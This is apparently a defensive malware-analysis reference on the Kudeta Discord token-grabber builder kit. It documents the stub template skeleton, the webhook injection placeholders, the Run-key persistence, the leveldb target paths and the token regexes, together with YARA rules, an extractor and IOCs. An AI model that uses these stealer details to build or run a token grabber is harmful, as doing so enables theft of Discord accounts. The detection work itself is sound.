# Kudeta — family reference

Kudeta ("K.T.G | Kudeta Token Grabber", owner "The Kudeta") is a commercial
Discord token-grabber *builder kit*: a WinForms **MetroFramework** GUI that
generates token-grabber stubs by **in-memory C# compilation** (CodeDom-style
provider, `/win32icon`) of a stub source template embedded as the managed
resource `stringSource`. The builder carries a sale EULA ("…software sold by
The Kudeta…"); the stub steals Discord tokens only (leveldb regex scan),
plus account info via the Discord API and the victim IP, exfiltrated to the
operator's webhook. There is **no crypto anywhere in the family** — the
webhook is injected as a plaintext placeholder replacement
(`%INSERT_WEBHOOK%`) and lands as a plaintext `ldstr` in the built stub's
`#US` heap. The extractor recovers the webhook, the startup flag (Run-key
value "Discord Token Grabber") and the fake-error pair from built samples,
and identifies the builder by its title/placeholders/resource.

*(The same single kit binary is also covered by a second, lineage-focused
analysis under the key `kudeta-token-grabber` — see
`docs/families/KudetaTokenGrabber.md` for the NightfallGT-lineage view; one
extractor and two YARA suites cover the kit.)*

## 1. Family overview

* **Lineage:** commercial Discord token grabber "K.T.G | Kudeta Token
  Grabber" by "The Kudeta" (EULA embedded in builder: "…software sold by
  The Kudeta…"). Stub scope = Discord tokens only — no browser
  passwords/cookies/wallets.
* **Language/toolchain:** builder = C#/.NET (PE32, CLR, 3 sections,
  MetroFramework.Design/Fonts shipped). Stub = C# single-file program
  compiled at build time via CodeDom-style provider (referenced strings:
  `System.dll`, `System.Drawing.dll`, `System.Net.Http.dll`,
  `System.Windows.Forms.dll`, `mscorlib.dll`, `/win32icon:"…"`,
  compiler "Line number/Error Number" reporting).
* **Packer:** none. No overlay. Builder is 73 216 bytes.
* **Actor hints:** "The Kudeta" owner; window title
  `K.T.G | Kudeta Token Grabber`; About tab `About The Kudeta`.
* **Components inventory** (under `kudeta-token-grabber-7z/`):

| component | path | size | sha256 |
|---|---|---|---|
| builder | `Kudeta Token Grabber.exe` | 73 216 | `fc7e82dc214188831efae46d0dc01e453a40a46d31a77aa7354c28bd7be1f286` |
| Metro UI lib | `MetroFramework.dll` | 353 280 | `c2c12d31b4844e29de31594fc9632a372a553631de0a0a04c8af91668e37cf49` |
| Metro design lib | `MetroFramework.Design.dll` | 16 896 | `0a4a96082e25767e…` |
| Metro fonts lib | `MetroFramework.Fonts.dll` | 672 256 | `c843869aaca5135c…` |
| **stub template (extracted this analysis)** | `_w5b/kudeta_stub_source.cs` (from managed resource entry 3) | 8 843 B resource | — |

Builder .NET resources: entry 1 = Icon + "The Kudeta" EULA strings
(18 000 B), entry 3 = `stringSource` stub C# source. The stub source was
recovered 100% statically (no execution). **No shipped stub, no panel in
the corpus** — only the builder plus its embedded template.

## 2. Kit provenance

The kit arrived inside the Ultimate-Stealer-Collection batch under
`x/kudeta-token-grabber/kudeta-token-grabber-7z/` as builder + three
third-party MetroFramework libraries (2016-era UI libraries, not malware) +
no authored detection logic. All deliverables were re-derived by fresh
static analysis (CLR resource parsing, #Strings/#US heap dumps). Embedded
sale/credit evidence: the EULA text in managed resource entry 1 names "The
Kudeta" as seller (611 + 1 649 chars of EULA text; full text in
`_w5b/kudeta_res_1.resources`). The stub template's footer credits
`made by NightfallGT | github.com/NightfallGT` — the public
"Simple Discord Token Grabber" source the kit wraps (lineage detail in the
companion doc). No sale thread/price survives outside the EULA itself.

## 3. Technical analysis

### Config storage — builder-side

* The **stub template** lives in the builder's managed embedded resource
  **`stringSource`** (CLR Resources dir RVA 0x6974, size 35 488; entry 3 =
  BEEFCACE `.resources`, ASCII string value, 7-bit-length prefixed):

```csharp
namespace GrabberBuilderCODE {
    class Program {
        static void Main() {
            Webhook wh = new Webhook("%INSERT_WEBHOOK%");
            %CODE_BLOCK_1%      // -> "StartUp();"           (Add to Startup)
            %CODE_BLOCK_2%      // -> fake-error MessageBox (Title/Message)
            … Grab(); wh.SendToken(…); } }
    class Webhook { … FormUrlEncoded POST … }
}
```

* **Builder injection (`#US` heap literals):** replace `%INSERT_WEBHOOK%`
  → operator webhook; `%CODE_BLOCK_1%` → `StartUp();` if "Add to Startup";
  `%CODE_BLOCK_2%` → `new Thread(() => MessageBox.Show("<msg>","<title>",
  MessageBoxButtons.OK, MessageBoxIcon.Error)).Start();` if "Fake Error";
  then in-memory compile with references + `/win32icon:<ico>`; output
  `output.exe` / `<Exe Name>.exe`.
* **Built-sample storage:** the webhook URL is a plaintext `ldstr` in the
  stub's `#US` heap; namespace `GrabberBuilderCODE` in `#Strings`.

### Crypto

* **None anywhere in the family.** No config encryption, no victim crypto
  (tokens are read as plaintext regex matches from Discord/Chromium
  leveldb `.ldb/.log` files). Verified by byte-level extraction of the
  stub template from the real builder binary plus a grep-negative for
  `CryptUnprotectData`/`Aes`/`Rijndael` symbols in the 8 843-byte stub
  source and builder metadata — the decrypt-requirement is satisfied
  vacuously by proving absence.

### Stub behavior (from the recovered template)

* Persistence (if enabled): Run key `HKCU\SOFTWARE\Microsoft\Windows\
  CurrentVersion\Run`, value name **"Discord Token Grabber"**
  (value = `%TEMP%\<process>.exe`).
* IP service `https://ip4.seeip.org`; token validation
  `https://discordapp.com/api/v8/users/@me`; avatar
  `https://cdn.discordapp.com/avatars/<id>/<avatarId>`.
* Token regexes `[\w-]{24}\.[\w-]{6}\.[\w-]{27}` and `mfa\.[\w-]{84}`;
  leveldb targets Discord\discordcanary\discordptb\Opera\Chrome\Brave\
  Yanzex `Local Storage\leveldb`.
* No anti-analysis / no anti-VM — a simple public-grade kit.

## 4. YARA suite — `rules/kudeta_suite.yar`

2 public rules, PE-guarded (`uint16(0) == 0x5A4D`), `meta.family =
"Kudeta Token Grabber"`.

| Rule | Weight | Detects what | Condition |
|---|---|---|---|
| `Kudeta_Suite` | 3 (high conf.) | `GrabberBuilderCODE` (namespace token — in the builder resource **and** in `#Strings` of every built stub) OR wide `K.T.G \| Kudeta Token Grabber` (builder title) | MZ and 1-of-2 |
| `Kudeta_Suite_Support` | 1 (low conf.) | 2-of-6: `%INSERT_WEBHOOK%`, `Discord Token Grabber` (Run-key literal), `https://ip4.seeip.org`, wide `Compiling Tokengrabber..`, `The Kudeta`, `mfa\.[\w-]{84}` | MZ and 2-of-6 |

Anchor table (from `work/analysis/kudeta/anchors.json`; FP checks were run
vs luna-grabber, 44caliber, bytetools-token-stealer — 0 hits):

| anchor | context | weight | placement |
|---|---|---|---|
| `GrabberBuilderCODE` | stub namespace token; builder resource + every build's `#Strings` | 3 | Suite |
| `K.T.G \| Kudeta Token Grabber` (wide) | builder Form1.Text | 3 | Suite |
| `%INSERT_WEBHOOK%` | stub template placeholder in `stringSource` | 2 | Support |
| `Discord Token Grabber` | HKCU Run value name in `StartUp()` | 2 | Support |
| `https://ip4.seeip.org` | stub IP service (uncommon provider) | 2 | Support |
| `Compiling Tokengrabber..` (wide) | builder status label | 2 | Support |
| `The Kudeta` | EULA owner attribution | 2 | Support |
| `mfa\.[\w-]{84}` | MFA token regex — industry-standard | 1 | Support — demoted by design |

Lineage notes (demotions / cross-family fires):

* **No entry for this family in `work/demotion_log.json`**; the suite
  header demotes only the generic `mfa\.[\w-]{84}` regex to the supporting
  rule (never identifies alone).
* Cross-family fires in the v0.3 FP matrix for the kit's single binary
  (`Kudeta Token Grabber.exe`):
  * `Mercurial_Suite_Support` fires on the Kudeta builder — the shared
    **NightfallGT-lineage builder markers** (`%INSERT_WEBHOOK%`,
    `ip4.seeip.org`, NightfallGT footer) also exist in the Mercurial
    grabber; the sibling analysis (W4-c) therefore downgraded
    `%INSERT_WEBHOOK%` from family-unique to shared-lineage. It is
    weight-2/support here accordingly.
  * `KudetaTokenGrabber_Suite`/`_Support` (the sibling family's rules) also
    fire on the same binary — expected, since both analyses/suites target
    this one kit.
* No *outbound* fires: this suite's rules fire on nothing outside the
  Kudeta corpus (both weight-3 anchors are kit-exclusive).

## 5. Extractor — `toolsrc/kudetaextractor` (binary: `extractors/Kudeta`)

```
Usage:   kudetaextractor <sample-path>
Output:  [Kudeta] progress lines on stdout
         Kudeta_extractor_output.json written to the CWD and announced
         with KSEXTRACT:JSONFILE:<path>
Exit:    0 = ran to completion (also for non-PE / not-family); non-zero
         only for operational failures
```

Go; static parse only (never executed, no network, no writes outside the
CWD JSON artifact). **One extractor covers both reports**
(`analysis/kudeta` + `analysis/kudeta-token-grabber`).

* **Builder detection gates:** the `K.T.G` title, `Compiling
  Tokengrabber..` status label, the `%INSERT_WEBHOOK%` /
  `%CODE_BLOCK_1%` / `%CODE_BLOCK_2%` placeholders, the `stringSource`
  managed resource, the NightfallGT footer, `ip4.seeip.org` — variant
  `builder` (no live IOC: the builder ships blank).
* **Built-stub detection gates:** `GrabberBuilderCODE` namespace token in
  `#Strings`; then
  * webhook = the `#US` literal matching
    `https://discord(app)?\.com/api/webhooks/\d+/[\w-]+` (operand of
    `new Webhook("…")`);
  * startup flag = the `Discord Token Grabber` Run-key literal;
  * fake error = the MessageBox title/message literal pair;
  * behavior markers: `ip4.seeip.org`,
    `discordapp.com/api/v8/users/@me`, token regex literals.
* **JSON output shape:** `tool, version, input, family, identified,
  components[], config{fields{webhook, startup_enabled, fake-error pair}},
  iocs{}`.

## 6. IOCs

No live operator webhook exists in the corpus (the builder ships blank —
template placeholder only). Recovered kit indicators:

| kind | value | source |
|---|---|---|
| brand title | `K.T.G \| Kudeta Token Grabber` (Form title) | builder `#US` |
| owner attribution | `The Kudeta` (EULA) | builder managed resource entry 1 |
| IP service | `https://ip4.seeip.org` | stub source (`stringSource`) |
| token validation API | `https://discordapp.com/api/v8/users/@me` | stub source |
| avatar CDN | `https://cdn.discordapp.com/avatars/<userId>/<avatarId>` | stub source |
| persistence key | `HKCU\…\CurrentVersion\Run` → value **`Discord Token Grabber`** (`%TEMP%\<process>.exe`) | stub source |
| lineage footer | `made by NightfallGT \| github.com/NightfallGT` | stub source |

## 7. Validation record

From `work/validations/kudeta.json` (extractor validation, real corpus
target — this record covers the shared extractor for both family keys):

* **Target:** the real corpus builder
`…/kudeta-token-grabber-7z/Kudeta Token Grabber.exe` — `identified:
true`, `exit 0`, built: true; variant `builder` (K.T.G title,
`Compiling Tokengrabber..`, all three placeholders, `stringSource`
resource, NightfallGT footer, `ip4.seeip.org`).
* **No shipped built stub exists in the corpus** (CodeDom compiles fresh),
  so the stub leg was exercised on a **synthetic copy**
  (`GrabberBuilderCODE` into `#Strings`; webhook +
  `Discord Token Grabber` Run-key literal into `#US`): variant
  `built_sample`, webhook IOC + `startup_enabled` recovered.
* **Negative controls:** `MetroFramework.dll` → `identified: false`,
  `exit 0` (third-party UI library correctly rejected).
* Build hygiene: `go build` + `go vet` clean.

## 8. Limitations & known gaps

1. **Builder-only corpus:** no shipped stub exists; the built-stub layout
   (webhook `ldstr` in `#US`, Run-key literal) is proven from the embedded
   source and a synthetic copy, never from a real operator build. The
   CodeDom compile chain itself is inferred from compiler strings, not
   observed executing.
2. **One binary:** the family has exactly one real family binary in the
   corpus — the rules are thin (two weight-3 anchors) but precise.
3. **Shared-lineage ceiling:** `%INSERT_WEBHOOK%`, `ip4.seeip.org` and the
   NightfallGT footer are shared with the Mercurial grabber (same public
   NightfallGT-derived builder lineage). A re-branded Kudeta builder
   (different title, different namespace) would evade both weight-3
   anchors and score only as NightfallGT-lineage.
4. **Fake-error text is runtime-composed:** `%CODE_BLOCK_1/2%` content is
   composed from UI fields at build time — the exact IL of the fake-error
   MessageBox in stubs is not pre-computable here.
5. **Other versions unknown:** whether "The Kudeta" shipped runtime-.NET or
   obfuscated variants of the builder is unknown; this builder compiles
   clean C#.
6. **EULA only partially quoted:** 611 + 1 649 chars of EULA text in
   resource entry 1 — full text in `_w5b/kudeta_res_1.resources` (not
   reproduced here).
